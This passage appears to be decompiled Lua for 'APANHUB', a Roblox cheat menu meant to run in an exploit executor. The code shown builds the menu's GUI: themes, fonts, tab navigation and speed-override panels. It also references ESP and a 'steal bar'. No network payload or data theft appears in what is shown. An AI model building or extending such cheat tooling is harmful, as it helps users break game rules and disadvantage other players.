    v27.Size = UDim2.new(1, 0, 1, 0)
    v27.BackgroundTransparency = 1
    v27.ScaleType = Enum.ScaleType.Crop
    v27.ZIndex = 0
    v27.Parent = v22
    local v28 = Instance.new("UICorner", v27)
    v28.CornerRadius = UDim.new(0, 12)
    v4.bgAssets = {}
    local v29 = getcustomasset or getsynasset
    for v33, v34 in ipairs(v4.BG_ORDER) do
        local v35, v36 = pcall(function() -- [fn_2_20]
            local w1 = "apanhub_bg_" .. (v34 .. ".jpg")
            writefile(w1, v26(v4.BG_DATA[v34]))
            return v29(w1)
        end)
        if not (v35 and v36) then
            continue
        end
        v4.bgAssets[v34] = v36
    end
    local v29 = Instance.new("Frame")
    v29.Name = "Veil"
    v29.Size = UDim2.new(1, 0, 1, 0)
    v29.BackgroundColor3 = v5
    v29.BackgroundTransparency = v4.DIM[v4.saved.dim]
    v29.BorderSizePixel = 0
    v29.ZIndex = 0
    v29.Parent = v22
    local v30 = Instance.new("UICorner", v29)
    v30.CornerRadius = UDim.new(0, 12)
    v4.applyBackground = function() -- [fn_2_21]
        local w1 = v4.saved.bg
        local w2 = v4.bgAssets[w1]
        v27.Image = w2 or ""
        v29.BackgroundTransparency = v4.DIM[v4.saved.dim] or 0.44
    end
    v4.setBackground = function(b1) -- [fn_2_22]
        v4.saved.bg = b1
        v4.applyBackground()
        v4.save()
    end
    v4.setDim = function(b1) -- [fn_2_23]
        v4.saved.dim = b1
        v4.applyBackground()
        v4.save()
    end
    local v31 = Instance.new("Frame")
    v31.Name = "Header"
    v31.Size = UDim2.new(1, 0, 0, v19)
    v31.BackgroundColor3 = Color3.new(1, 1, 1)
    v31.BorderSizePixel = 0
    v31.Parent = v22
    local v32 = Instance.new("UICorner", v31)
    v32.CornerRadius = UDim.new(0, 12)
    local v33 = Instance.new("Frame")
    v33.Size = UDim2.new(1, 0, 0, 12)
    v33.Position = UDim2.new(0, 0, 1, -12)
    v33.BackgroundColor3 = Color3.new(1, 1, 1)
    v33.BorderSizePixel = 0
    v33.Parent = v31
    local v34 = Instance.new("UIGradient", v31)
    local v35 = Instance.new("UIGradient", v33)
    local v36 = Instance.new("TextLabel")
    v36.BackgroundTransparency = 1
    v36.Position = UDim2.new(0, 38, 0, 0)
    v36.Size = UDim2.new(0, 88, 1, 0)
    v36.Text = "APANHUB"
    v36.Font = Enum.Font.FredokaOne
    v36.TextSize = 16
    v36.TextColor3 = Color3.new(1, 1, 1)
    v36.TextXAlignment = Enum.TextXAlignment.Left
    v36.ZIndex = 2
    v36.Parent = v31
    local v37 = Instance.new("UIStroke", v36)
    v37.Color = v13
    v37.Thickness = 1.5
    local v38 = Instance.new("ImageLabel")
    v38.Size = UDim2.new(0, 26, 0, 26)
    v38.Position = UDim2.new(0, 7, 0.5, -13)
    v38.BackgroundColor3 = v6
    v38.Image = "rbxthumb://type=AvatarHeadShot&id=" .. (v3.UserId .. "&w=150&h=150")
    v38.ZIndex = 2
    v38.Parent = v31
    local v39 = Instance.new("UICorner", v38)
    v39.CornerRadius = UDim.new(1, 0)
    local v40 = Instance.new("UIStroke", v38)
    v40.Color = Color3.new(1, 1, 1)
    v40.Thickness = 1.5
    local v41 = Instance.new("TextButton")
    v41.Size = UDim2.new(0, 20, 0, 16)
    v41.Position = UDim2.new(1, -28, 0.5, -8)
    v41.BackgroundColor3 = v13
    v41.Text = "-"
    v41.Font = Enum.Font.GothamBold
    v41.TextSize = 12
    v41.TextColor3 = Color3.new(1, 1, 1)
    v41.AutoButtonColor = false
    v41.ZIndex = 3
    v41.Parent = v31
    local v42 = Instance.new("UICorner", v41)
    v42.CornerRadius = UDim.new(0, 4)
    local v43 = Instance.new("Frame")
    v43.Name = "Content"
    v43.Size = UDim2.new(1, -((38 + v17) + 10), 1, -((v19 + (v20 * 2)) + v16))
    v43.Position = UDim2.new(0, 38, 0, v19 + v20)
    v43.BackgroundTransparency = 1
    v43.BorderSizePixel = 0
    v43.Parent = v22
    v4.ckey = function(b1) -- [fn_2_24]
        return ((math.floor((b1.R * 255) + 0.5) * 65536) + (math.floor((b1.G * 255) + 0.5) * 256)) + math.floor((b1.B * 255) + 0.5)
    end
    v4.save = function() -- [fn_2_25]
        pcall(function() -- [fn_2_25_1]
            local x1 = "ApanHubTheme_" .. (tostring(v3.UserId) .. ".json")
            writefile(x1, game:GetService("HttpService"):JSONEncode(v4.saved))
        end)
    end
    v4.roots = function() -- [fn_2_26]
        local w1 = {v21}
        local w2 = v3:FindFirstChild("PlayerGui")
        local w3 = w2 and w2:FindFirstChild("ApanMobilePanel")
        if w3 then
            w1[(#w1) + 1] = w3
        end
        local w4 = w2 and w2:FindFirstChild("ApanStealBar")
        if w4 then
            w1[(#w1) + 1] = w4
        end
        return w1
    end
    v4.strokeGrad = Instance.new("UIGradient", v24)
    v4.refreshGradients = function() -- [fn_2_27]
        local w1 = v6:Lerp(v8, 0.16)
        local w2 = w1:Lerp(Color3.new(1, 1, 1), 0.3)
        local w3 = ColorSequence.new({ColorSequenceKeypoint.new(0, w1), ColorSequenceKeypoint.new(0.5, w2), ColorSequenceKeypoint.new(1, w1)})
        v34.Color = w3
        v35.Color = w3
        v4.strokeGrad.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, v7), ColorSequenceKeypoint.new(0.42, v7), ColorSequenceKeypoint.new(0.5, v12), ColorSequenceKeypoint.new(0.58, v7), ColorSequenceKeypoint.new(1, v7)})
    end
    v4.sweeps = {}
    v4.addSweep = function(b1, b2, b3, b4) -- [fn_2_28]
        local w5 = Instance.new("Frame")
        w5.Name = "ApanSweep"
        w5.AnchorPoint = Vector2.new(0.5, 0.5)
        w5.Size = UDim2.new(0.28, 0, 2.2, 0)
        w5.Position = UDim2.new(-0.4, 0, 0.5, 0)
        w5.Rotation = b4 or 18
        w5.BackgroundColor3 = Color3.new(1, 1, 1)
        w5.BorderSizePixel = 0
        w5.ZIndex = 20
        w5.Visible = false
        w5.Parent = b1
        local w6 = Instance.new("UIGradient", w5)
        w6.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(0.5, 0.86), NumberSequenceKeypoint.new(1, 1)})
        v4.sweeps[(#v4.sweeps) + 1] = {frame = w5, period = b2 or 5, off = b3 or 0}
        return w5
    end
    v4.setShine = function(b1) -- [fn_2_29]
        v4.saved.shine = (b1 and true) or false
        if b1 then
            v24.Color = Color3.new(1, 1, 1)
            v4.strokeGrad.Enabled = true
            v4.refreshGradients()
            if not v4.fxConn then
                v4.fxConn = game:GetService("RunService").RenderStepped:Connect(function() -- [fn_2_29_1]
                    if not v21.Parent then
                        if v4.fxConn then
                            v4.fxConn:Disconnect()
                        end
                        v4.fxConn = nil
                        return
                    end
                    local x1 = os.clock()
                    local x2 = ((x1 % 5) / 5) / 0.36
                    local x3 = Vector2.new(((x2 <= 1) and ((-1) + (2 * x2))) or (-1), 0)
                    v34.Offset = x3
                    v35.Offset = x3
                    v4.strokeGrad.Rotation = (x1 * 70) % 360
                    for x7, x8 in ipairs(v4.sweeps) do
                        local x9 = (((x1 + x8.off) % x8.period) / x8.period) / 0.3
                        if x9 <= 1 then
                            x8.frame.Visible = true
                            x8.frame.Position = UDim2.new((-0.2) + (1.4 * x9), 0, 0.5, 0)
                            continue
                        end
                        x8.frame.Visible = false
                    end
                end)
            end
        else
            if v4.fxConn then
                v4.fxConn:Disconnect()
            end
            v4.fxConn = nil
            v4.strokeGrad.Enabled = false
            v24.Color = v8
            v34.Offset = Vector2.new(-1, 0)
            v35.Offset = Vector2.new(-1, 0)
            for w5, w6 in ipairs(v4.sweeps) do
                w6.frame.Visible = false
            end
        end
    end
    v4.THEME_KEYS = {"BG", "PANEL", "LINE", "ACCENT", "ACCENT_D", "TEXT", "TEXT_D", "BLUE", "BLUE_D"}
    v4.applyTheme = function(b1) -- [fn_2_30]
        local w2 = v4.THEMES[b1]
        local w3 = v4.THEMES[v4.themeName]
        if (not w2) or (not w3) then
            return
        end
        local w4 = {}
        for w8, w9 in ipairs(v4.THEME_KEYS) do
            w4[v4.ckey(w3[w9])] = w2[w9]
        end
        local w5, w6, w7 = w2.BG, w2.PANEL, w2.LINE
        v5 = w5
        v6 = w6
        v7 = w7
        local w5, w6 = w2.ACCENT, w2.ACCENT_D
        v8 = w5
        v9 = w6
        local w5, w6 = w2.TEXT, w2.TEXT_D
        v10 = w5
        v11 = w6
        local w5, w6 = w2.BLUE, w2.BLUE_D
        v12 = w5
        v13 = w6
        if w3 ~= w2 then
            local w5 = v4.ckey
            local w6 = function(c1, c2) -- [fn_2_30_1]
                local x3 = w4[w5(c1[c2])]
                if x3 then
                    c1[c2] = x3
                end
            end
            for w10, w11 in ipairs(v4.roots()) do
                for w15, w16 in ipairs(w11:GetDescendants()) do
                    if not (not w16:GetAttribute("ApanNoTheme")) then
                        continue
                    end
                    if w16:IsA("GuiObject") then
                        w6(w16, "BackgroundColor3")
                        if (w16:IsA("TextLabel") or w16:IsA("TextButton")) or w16:IsA("TextBox") then
                            w6(w16, "TextColor3")
                            w6(w16, "TextStrokeColor3")
                        elseif w16:IsA("ImageLabel") or w16:IsA("ImageButton") then
                            w6(w16, "ImageColor3")
                        end
                        if w16:IsA("ScrollingFrame") then
                            w6(w16, "ScrollBarImageColor3")
                        end
                    elseif w16:IsA("UIStroke") then
                        w6(w16, "Color")
                    end
                end
            end
        end
        v4.themeName = b1
        v4.saved.theme = b1
        v4.refreshGradients()
        if not v4.saved.shine then
            v24.Color = v8
        end
        if v4.onEspTheme then
            pcall(v4.onEspTheme)
        end
        if v4.onSpeedTheme then
            pcall(v4.onSpeedTheme)
        end
        if v4.afterTheme then
            pcall(v4.afterTheme)
        end
        v4.save()
    end
    v4.fontList = {{name = "Default", font = nil}}
    local v44 = {}
    for v48, v49 in ipairs(Enum.Font:GetEnumItems()) do
        if not (v49.Name ~= "Unknown") then
            continue
        end
        v44[(#v44) + 1] = v49
    end
    table.sort(v44, function(b1, b2) -- [fn_2_31]
        return b1.Name < b2.Name
    end)
    for v48, v49 in ipairs(v44) do
        v4.fontList[(#v4.fontList) + 1] = {name = v49.Name, font = v49}
    end
    v4.F = {orig = setmetatable({}, {__mode = "k"}), size = setmetatable({}, {__mode = "k"}), hooked = {}, token = 0, current = nil}
    local v44 = v4.F
    local v45 = game:GetService("TextService")
    local v46 = function(b1) -- [fn_2_32]
        return (b1:IsA("TextLabel") or b1:IsA("TextButton")) or b1:IsA("TextBox")
    end
    local v47 = function(b1) -- [fn_2_33]
        if b1.TextScaled or b1.TextWrapped then
            return
        end
        local w2 = b1.AbsoluteSize.X - 8
        if w2 <= 12 then
            return
        end
        local w3, w4 = pcall(function() -- [fn_2_33_1]
            return v45:GetTextSize(b1.Text, v44.size[b1], b1.Font, Vector2.new(10000, 10000)).X
        end)
        if (w3 and w4) and (w4 > w2) then
            b1.TextSize = math.max(7, math.floor((v44.size[b1] * w2) / w4))
        end
    end
    v44.applyOne = function(b1, b2) -- [fn_2_34]
        if not v46(b1) then
            return
        end
        if b1:GetAttribute("ApanFontLock") then
            return
        end
        if v44.orig[b1] == nil then
            v44.orig[b1] = b1.Font
            v44.size[b1] = b1.TextSize
        end
        local w3 = b2
        local w4 = b1.Text
        if (w3 and (w4 ~= "")) and (not w4:find("%w")) then
            local w5, w6 = pcall(function() -- [fn_2_34_1]
                return utf8.len(w4)
            end)
            if (w5 and w6) and (w6 <= 1) then
                w3 = nil
            end
        end
        pcall(function() -- [fn_2_34_2]
            b1.Font = w3 or v44.orig[b1]
            if not b1.TextScaled then
                b1.TextSize = v44.size[b1]
            end
        end)
        if w3 then
            pcall(v47, b1)
        end
    end
    v44.hook = function(b1) -- [fn_2_35]
        if v44.hooked[b1] then
            return
        end
        v44.hooked[b1] = true
        b1.DescendantAdded:Connect(function(c1) -- [fn_2_35_1]
            if v44.current and v46(c1) then
                task.defer(v44.applyOne, c1, v44.current)
            end
        end)
    end
    v44.applyAll = function(b1) -- [fn_2_36]
        v44.token = v44.token + 1
        local w2 = v44.token
        task.spawn(function() -- [fn_2_36_1]
            local x1 = 0
            for x5, x6 in ipairs(v4.roots()) do
                for x10, x11 in ipairs(x6:GetDescendants()) do
                    if w2 ~= v44.token then
                        return
                    end
                    v44.applyOne(x11, b1)
                    x1 = x1 + 1
                    if not ((x1 % 250) == 0) then
                        continue
                    end
                    task.wait()
                end
            end
        end)
    end
    v4.setFont = function(b1, b2) -- [fn_2_37]
        local w3 = v4.fontList[1]
        for w7, w8 in ipairs(v4.fontList) do
            if not (w8.name == b1) then
                continue
            end
            w3 = w8
        end
        v4.F.current = w3.font
        v4.saved.font = (w3.font and w3.name) or nil
        v4.fontName = w3.name
        for w7, w8 in ipairs(v4.roots()) do
            v4.F.hook(w8)
        end
        v4.F.applyAll(v4.F.current)
        if v4.afterFont then
            pcall(v4.afterFont)
        end
        if not b2 then
            v4.save()
        end
    end
    v4.onMenuShown = function() -- [fn_2_38]
        if v4.saved.font then
            v4.setFont(v4.saved.font, true)
        end
    end
    local v44 = {}
    local v45 = nil
    local v46 = {}
    local v47 = {uiLocked = false, buttonsLocked = false, apply = {}}
    local v48 = {}
    local v49 = function(b1, b2) -- [fn_2_39]
        local w3 = Instance.new("Frame")
        w3.BackgroundTransparency = 1
        w3.Size = UDim2.new(1, 0, 0, 16)
        w3.LayoutOrder = b1
        w3.Parent = v45
        local w4 = Instance.new("Frame")
        w4.Size = UDim2.new(0, 2, 0, 10)
        w4.Position = UDim2.new(0, 0, 0.5, -5)
        w4.BackgroundColor3 = v12
        w4.BorderSizePixel = 0
        w4.Parent = w3
        local w5 = Instance.new("TextLabel")
        w5.BackgroundTransparency = 1
        w5.Position = UDim2.new(0, 8, 0, 0)
        w5.Size = UDim2.new(0, 80, 1, 0)
        w5.Text = b2
        w5.Font = Enum.Font.GothamBold
        w5.TextSize = 10
        w5.TextColor3 = v11
        w5.TextXAlignment = Enum.TextXAlignment.Left
        w5.Parent = w3
        local w6 = Instance.new("Frame")
        w6.Size = UDim2.new(1, -90, 0, 1)
        w6.Position = UDim2.new(0, 90, 0.5, 0)
        w6.BackgroundColor3 = v7
        w6.BorderSizePixel = 0
        w6.Parent = w3
        return w3
    end
    local v50 = function(b1, b2) -- [fn_2_40]
        local w3 = Instance.new("Frame")
        w3.BackgroundColor3 = v6
        w3.BorderSizePixel = 0
        w3.Size = UDim2.new(1, 0, 0, b2)
        w3.LayoutOrder = b1
        w3.Parent = v45
        local w4 = Instance.new("UICorner", w3)
        w4.CornerRadius = UDim.new(0, 8)
        local w5 = Instance.new("UIStroke", w3)
        w5.Color = v7
        w5.Thickness = 1
        return w3
    end
    local v51 = function(b1, b2, b3, b4) -- [fn_2_41]
        local w5 = game:GetService("TweenService")
        local w6 = Instance.new("Frame")
        w6.Size = UDim2.new(0, 34, 0, 18)
        w6.Position = b2
        w6.BackgroundColor3 = (b3 and v9) or v5
        w6.Parent = b1
        local w7 = Instance.new("UICorner", w6)
        w7.CornerRadius = UDim.new(1, 0)
        local w8 = Instance.new("UIStroke", w6)
        w8.Color = (b3 and v8) or v7
        w8.Thickness = 1
        local w9 = Instance.new("TextButton")
        w9.Size = UDim2.new(0, 14, 0, 14)
        w9.Position = (b3 and UDim2.new(1, -16, 0.5, -7)) or UDim2.new(0, 2, 0.5, -7)
        w9.BackgroundColor3 = (b3 and v12) or v11
        w9.Text = ""
        w9.AutoButtonColor = false
        w9.Parent = w6
        local w10 = Instance.new("UICorner", w9)
        w10.CornerRadius = UDim.new(1, 0)
        local w11 = b3
        local w12 = function(c1) -- [fn_2_41_1]
            local x2 = (w11 and UDim2.new(1, -16, 0.5, -7)) or UDim2.new(0, 2, 0.5, -7)
            local x3 = (w11 and v12) or v11
            local x4 = (w11 and v9) or v5
            if c1 then
                local x5 = TweenInfo.new(0.14, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
                w5:Create(w9, x5, {Position = x2, BackgroundColor3 = x3}):Play()
                w5:Create(w6, x5, {BackgroundColor3 = x4}):Play()
            else
                w9.Position = x2
                w9.BackgroundColor3 = x3
                w6.BackgroundColor3 = x4
            end
            w8.Color = (w11 and v8) or v7
        end
        w9.MouseButton1Click:Connect(function() -- [fn_2_41_2]
            w11 = not w11
            w12(true)
            if b4 then
                b4(w11)
            end
        end)
        if (b1 and (b1.Name ~= "")) and b2 then
            v48[b1.Name .. (":" .. tostring(b2.Y.Offset))] = {get = function() -- [fn_2_41_3]
                return w11
            end, set = function(c1) -- [fn_2_41_4]
                w11 = c1
                w12(false)
                if b4 then
                    b4(c1)
                end
            end}
        end
        return w6, function(c1) -- [fn_2_41_5]
            w11 = c1
            w12(false)
        end
    end
    local v52 = function(b1, b2, b3, b4) -- [fn_2_42]
        local w5 = Instance.new("TextLabel")
        w5.BackgroundTransparency = 1
        w5.Position = b2
        w5.Size = b4 or UDim2.new(0, 100, 0, 18)
        w5.Text = b3
        w5.Font = Enum.Font.Gotham
        w5.TextSize = 11
        w5.TextColor3 = v10
        w5.TextXAlignment = Enum.TextXAlignment.Left
        w5.Parent = b1
        return w5
    end
    local v53 = function(b1, b2, b3, b4, b5) -- [fn_2_43]
        local w6 = Instance.new("TextButton")
        w6.Size = b3
        w6.Position = b2
        w6.Text = b4
        w6.Font = Enum.Font.GothamBold
        w6.TextSize = 10
        w6.AutoButtonColor = false
        w6.BackgroundColor3 = (b5 and v9) or v5
        w6.TextColor3 = (b5 and v10) or v11
        w6.Parent = b1
        local w7 = Instance.new("UICorner", w6)
        w7.CornerRadius = UDim.new(0, 6)
        local w8 = Instance.new("UIStroke", w6)
        w8.Color = (b5 and v8) or v7
        w8.Thickness = 1
        return w6
    end
    local v54 = function(b1, b2, b3, b4, b5, b6, b7) -- [fn_2_44]
        local w8 = {}
        for w12, w13 in ipairs(b2) do
            local w14 = (w12 - 1) * (b5 + b7)
            w8[w12] = v53(b1, UDim2.new(0, w14, 0, b4), UDim2.new(0, b5, 0, b6), w13, w12 == b3)
        end
        for w12, w13 in ipairs(w8) do
            w13.MouseButton1Click:Connect(function() -- [fn_2_44_1]
                for x4, x5 in ipairs(w8) do
                    local x6 = x4 == w12
                    x5.BackgroundColor3 = (x6 and v9) or v5
                    x5.TextColor3 = (x6 and v10) or v11
                    local x7 = x5:FindFirstChildOfClass("UIStroke")
                    if not (x7) then
                        continue
                    end
                    x7.Color = (x6 and v8) or v7
                end
            end)
        end
        return w8
    end
    local v55 = v19
    local v56 = (v15 - v55) - v16
    local v57 = Instance.new("Frame")
    v57.Name = "SideLeft"
    v57.Size = UDim2.new(0, 32, 0, v56)
    v57.Position = UDim2.new(0, 0, 0, v55)
    v57.BackgroundColor3 = v6
    v57.BorderSizePixel = 0
    v57.Parent = v22
    local v58 = Instance.new("UICorner", v57)
    v58.CornerRadius = UDim.new(0, 0)
    local v59 = Instance.new("UIStroke", v57)
    v59.Color = v8
    v59.Thickness = 1.5
    local v60 = 22
    local v61 = v56 - (v60 * 2)
    local v62 = Instance.new("Frame")
    v62.Name = "TabHolder"
    v62.Size = UDim2.new(1, 0, 0, v61)
    v62.Position = UDim2.new(0, 0, 0, v60)
    v62.BackgroundTransparency = 1
    v62.BorderSizePixel = 0
    v62.Parent = v57
    local v63 = Instance.new("UIListLayout", v62)
    v63.SortOrder = Enum.SortOrder.LayoutOrder
    v63.Padding = UDim.new(0, 4)
    local v64 = {"MAIN", "COMBAT", "VISUALS", "CONFIG", "KEYBINDS", "SETTINGS"}
    local v65 = {}
    local v66 = function(b1, b2, b3, b4, b5) -- [fn_2_45]
        local w6 = Instance.new("TextButton")
        w6.Size = UDim2.new(1, 0, b4, -4)
        w6.LayoutOrder = b3
        w6.Text = ""
        w6.AutoButtonColor = false
        w6.BackgroundTransparency = 1
        w6.Visible = b5 == true
        w6.Parent = b1
        local w7 = (v61 * b4) - 4
        local w8 = Instance.new("TextLabel")
        w8.BackgroundTransparency = 1
        w8.AnchorPoint = Vector2.new(0.5, 0.5)
        w8.Position = UDim2.new(0.5, 0, 0.5, 0)
        w8.Size = UDim2.new(0, w7, 0, 28)
        w8.Text = b2
        w8.Font = Enum.Font.GothamBlack
        w8.TextSize = 10
        w8.TextWrapped = false
        w8.TextColor3 = (b5 and v12) or v11
        w8.Rotation = -90
        w8.Parent = w6
        v65[b2] = w8
        return w6
    end
    for v70, v71 in ipairs(v64) do
        v66(v62, v71, v70, 1, v71 == "MAIN")
    end
    local v67 = 1
    local v68 = function(b1) -- [fn_2_46]
        for w5, w6 in ipairs(v64) do
            if not (w6 == b1) then
                continue
            end
            v67 = w5
        end
        for w5, w6 in pairs(v65) do
            w6.TextColor3 = ((w5 == b1) and v12) or v11
            w6.Parent.Visible = w5 == b1
        end
        for w5, w6 in pairs(v44) do
            w6.Visible = w5 == b1
        end
    end
    for v72, v73 in pairs(v65) do
        v73.Parent.MouseButton1Click:Connect(function() -- [fn_2_47]
            v68(v72)
        end)
    end
    local v69 = function(b1) -- [fn_2_48]
        local w2 = Instance.new("TextButton")
        w2.Name = (b1 and "TabUp") or "TabDown"
        w2.Size = UDim2.new(1, 0, 0, v60)
        w2.Position = (b1 and UDim2.new(0, 0, 0, 0)) or UDim2.new(0, 0, 1, -v60)
        w2.Text = ""
        w2.AutoButtonColor = false
        w2.BackgroundTransparency = 1
        w2.Parent = v57
        local w3 = {}
        local w4
        local w5
        local w6
        local w7
        for w4 = -1, 1, 2 do
            local w8 = Instance.new("Frame")
            w8.AnchorPoint = Vector2.new(0.5, 0.5)
            w8.Size = UDim2.new(0, 10, 0, 3)
            w8.Position = UDim2.new(0.5, w4 * 3.4, 0.5, 0)
            w8.Rotation = (((b1 and 1) or (-1)) * w4) * 38
            w8.BackgroundColor3 = v12
            w8.BorderSizePixel = 0
            w8.Parent = w2
            local w9 = Instance.new("UICorner", w8)
            w9.CornerRadius = UDim.new(1, 0)
            table.insert(w3, w8)
        end
        local w4 = function(c1) -- [fn_2_48_1]
            for x5, x6 in ipairs(w3) do
                x6.BackgroundColor3 = c1
            end
        end
        w2.MouseButton1Down:Connect(function() -- [fn_2_48_2]
            w4(v11)
        end)
        w2.MouseButton1Up:Connect(function() -- [fn_2_48_3]
            w4(v12)
        end)
        w2.MouseLeave:Connect(function() -- [fn_2_48_4]
            w4(v12)
        end)
        return w2
    end
    local v70 = v69(true)
    local v71 = v69(false)
    v70.MouseButton1Click:Connect(function() -- [fn_2_49]
        local w1 = v67 - 1
        if w1 < 1 then
            w1 = #v64
        end
        v68(v64[w1])
    end)
    v71.MouseButton1Click:Connect(function() -- [fn_2_50]
        local w1 = v67 + 1
        if w1 > (#v64) then
            w1 = 1
        end
        v68(v64[w1])
    end)
    for v75, v76 in ipairs(v64) do
        local v77 = Instance.new("ScrollingFrame")
        v77.Name = v76
        v77.Size = UDim2.new(1, 0, 1, 0)
        v77.BackgroundTransparency = 1
        v77.BorderSizePixel = 0
        v77.ScrollBarThickness = 3
        v77.ScrollBarImageColor3 = v8
        v77.CanvasSize = UDim2.new(0, 0, 0, 0)
        v77.AutomaticCanvasSize = Enum.AutomaticSize.Y
        v77.Visible = v76 == "MAIN"
        v77.Parent = v43
        v44[v76] = v77
        local v78 = Instance.new("UIListLayout", v77)
        v78.SortOrder = Enum.SortOrder.LayoutOrder
        v78.Padding = UDim.new(0, 6)
        local v79 = Instance.new("UIPadding", v77)
        v79.PaddingTop = UDim.new(0, 2)
        v79.PaddingBottom = UDim.new(0, 4)
        v79.PaddingLeft = UDim.new(0, 2)
        v79.PaddingRight = UDim.new(0, 2)
    end
    v45 = v44.MAIN
    local v72, v73 = 60, 29
    local v74 = Instance.new("Frame")
    v74.Name = "SpeedPanel"
    v74.Size = UDim2.new(1, 0, 0, 92)
    v74.BackgroundColor3 = v6
    v74.BorderSizePixel = 0
    v74.LayoutOrder = 1
    v74.Parent = v45
    local v75 = Instance.new("UICorner", v74)
    v75.CornerRadius = UDim.new(0, 10)
    local v76 = Instance.new("UIStroke", v74)
    v76.Color = v8
    v76.Thickness = 1.5
    local v77 = Instance.new("TextLabel")
    v77.BackgroundTransparency = 1
    v77.Position = UDim2.new(0, 8, 0, 4)
    v77.Size = UDim2.new(0, 100, 0, 16)
    v77.Text = "SPEED"
    v77.Font = Enum.Font.GothamBold
    v77.TextSize = 11
    v77.TextColor3 = v12
    v77.TextXAlignment = Enum.TextXAlignment.Left
    v77.Parent = v74
    local v78 = function(b1, b2, b3, b4) -- [fn_2_51]
        v52(v74, UDim2.new(0, 8, 0, b1), b2, UDim2.new(0, 90, 0, 18))
        local w5 = Instance.new("TextBox")
        w5.Name = b3
        w5.Size = UDim2.new(0, 40, 0, 22)
        w5.Position = UDim2.new(1, -48, 0, b1 - 2)
        w5.BackgroundColor3 = v5
        w5.Text = tostring(b4)
        w5.Font = Enum.Font.GothamBold
        w5.TextSize = 12
        w5.TextColor3 = v10
        w5.TextXAlignment = Enum.TextXAlignment.Center
        w5.ClearTextOnFocus = false
        w5.Parent = v74
        local w6 = Instance.new("UICorner", w5)
        w6.CornerRadius = UDim.new(0, 6)
        local w7 = Instance.new("UIStroke", w5)
        w7.Color = v8
        w7.Thickness = 1.5
        w5:GetPropertyChangedSignal("Text"):Connect(function() -- [fn_2_51_1]
            local x1 = w5.Text:gsub("[^%d%.]", "")
            if w5.Text ~= x1 then
                w5.Text = x1
            end
        end)
        local w8 = b4
        w5.FocusLost:Connect(function() -- [fn_2_51_2]
            local x1 = tonumber(w5.Text)
            if (x1 and (x1 > 0)) and (x1 < math.huge) then
                w8 = x1
            else
                w5.Text = tostring(w8)
            end
        end)
        return w5
    end
    local v79 = v78(26, "Normal Speed", "NormalSpeed", v72)
    local v80 = v78(56, "Carry Speed", "CarrySpeed", v73)
    local v81 = Instance.new("TextButton")
    v81.Name = "ResetBtn"
    v81.Size = UDim2.new(0, 26, 0, 22)
    v81.Position = UDim2.new(1, -78, 0, 38)
    v81.BackgroundColor3 = v5
    v81.Text = "R"
    v81.Font = Enum.Font.GothamBold
    v81.TextSize = 12
    v81.TextColor3 = v12
    v81.AutoButtonColor = false
    v81.Parent = v74
    local v82 = Instance.new("UICorner", v81)
    v82.CornerRadius = UDim.new(0, 6)
    local v83 = Instance.new("UIStroke", v81)
    v83.Color = v8
    v83.Thickness = 1.5
    v81.MouseButton1Click:Connect(function() -- [fn_2_52]
        v79.Text = tostring(v72)
        v80.Text = tostring(v73)
    end)
    local v72 = Instance.new("Frame")
    v72.Name = "LargerSpeedPanel"
    v72.Size = UDim2.new(1, 0, 0, 92)
    v72.BackgroundColor3 = v6
    v72.BorderSizePixel = 0
    v72.LayoutOrder = 2
    v72.Parent = v45
    local v73 = Instance.new("UICorner", v72)
    v73.CornerRadius = UDim.new(0, 10)
    local v74 = Instance.new("UIStroke", v72)
    v74.Color = v8
    v74.Thickness = 1.5
    local v75 = Instance.new("TextLabel")
    v75.BackgroundTransparency = 1
    v75.Position = UDim2.new(0, 8, 0, 4)
    v75.Size = UDim2.new(0, 100, 0, 16)
    v75.Text = "CUSTOM 2"
    v75.Font = Enum.Font.GothamBold
    v75.TextSize = 11
    v75.TextColor3 = v12
    v75.TextXAlignment = Enum.TextXAlignment.Left
    v75.Parent = v72
    local v76 = Instance.new("TextButton")
    v76.Size = UDim2.new(0, 16, 0, 16)
    v76.Position = UDim2.new(1, -22, 0, 4)
    v76.BackgroundTransparency = 1
    v76.Text = "X"
    v76.Font = Enum.Font.GothamBold
    v76.TextSize = 12
    v76.TextColor3 = v11
    v76.AutoButtonColor = false
    v76.Parent = v72
    v76.MouseButton1Click:Connect(function() -- [fn_2_53]
        v72.Visible = false
    end)
    local v77 = Instance.new("TextLabel")
    v77.BackgroundTransparency = 1
    v77.Position = UDim2.new(0, 8, 0, 26)
    v77.Size = UDim2.new(0, 100, 0, 18)
    v77.Text = "Larger Normal"
    v77.Font = Enum.Font.Gotham
    v77.TextSize = 11
    v77.TextColor3 = v10
    v77.TextXAlignment = Enum.TextXAlignment.Left
    v77.Parent = v72
    local v78 = Instance.new("TextBox")
    v78.Name = "LargerNormalSpeed"
    v78.Size = UDim2.new(0, 36, 0, 22)
    v78.Position = UDim2.new(1, -44, 0, 24)
    v78.BackgroundColor3 = v5
    v78.Text = "100"
    v78.Font = Enum.Font.GothamBold
    v78.TextSize = 12
    v78.TextColor3 = v10
    v78.TextXAlignment = Enum.TextXAlignment.Center
    v78.ClearTextOnFocus = false
    v78.Parent = v72
    local v79 = Instance.new("UICorner", v78)
    v79.CornerRadius = UDim.new(0, 6)
    local v80 = Instance.new("UIStroke", v78)
    v80.Color = v8
    v80.Thickness = 1.5
    local v81 = Instance.new("TextLabel")
    v81.BackgroundTransparency = 1
    v81.Position = UDim2.new(0, 8, 0, 56)
    v81.Size = UDim2.new(0, 100, 0, 18)
    v81.Text = "Larger Carry"
    v81.Font = Enum.Font.Gotham
    v81.TextSize = 11
    v81.TextColor3 = v10
    v81.TextXAlignment = Enum.TextXAlignment.Left
    v81.Parent = v72
    local v82 = Instance.new("TextBox")
    v82.Name = "LargerCarrySpeed"
    v82.Size = UDim2.new(0, 36, 0, 22)
    v82.Position = UDim2.new(1, -44, 0, 54)
    v82.BackgroundColor3 = v5
    v82.Text = "80"
    v82.Font = Enum.Font.GothamBold
    v82.TextSize = 12
    v82.TextColor3 = v10
    v82.TextXAlignment = Enum.TextXAlignment.Center
    v82.ClearTextOnFocus = false
    v82.Parent = v72
    local v83 = Instance.new("UICorner", v82)
    v83.CornerRadius = UDim.new(0, 6)
    local v84 = Instance.new("UIStroke", v82)
    v84.Color = v8
    v84.Thickness = 1.5
    local v85 = Instance.new("TextButton")
    v85.Name = "ResetBtn2"
    v85.Size = UDim2.new(0, 26, 0, 26)
    v85.Position = UDim2.new(1, -78, 0, 36)
